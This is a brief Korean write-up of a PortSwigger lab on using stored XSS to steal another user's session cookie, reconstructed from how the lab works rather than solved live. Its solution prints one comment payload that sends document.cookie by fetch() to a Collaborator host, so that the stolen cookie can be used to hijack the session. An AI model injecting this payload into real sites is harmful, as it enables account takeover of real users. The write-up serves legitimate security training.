# XSS로 쿠키 탈취하기

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-stealing-cookies)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

Stored XSS로 다른 사용자의 세션 쿠키를 탈취해 그 계정으로 로그인.

## 풀이

댓글에:

```
<script>fetch('https://COLLABORATOR/?c='+document.cookie)</script>
```

Collaborator에 들어온 쿠키로 세션을 가로챈다.

## 포인트

- 쿠키에 HttpOnly가 없어야 JS로 읽힌다.
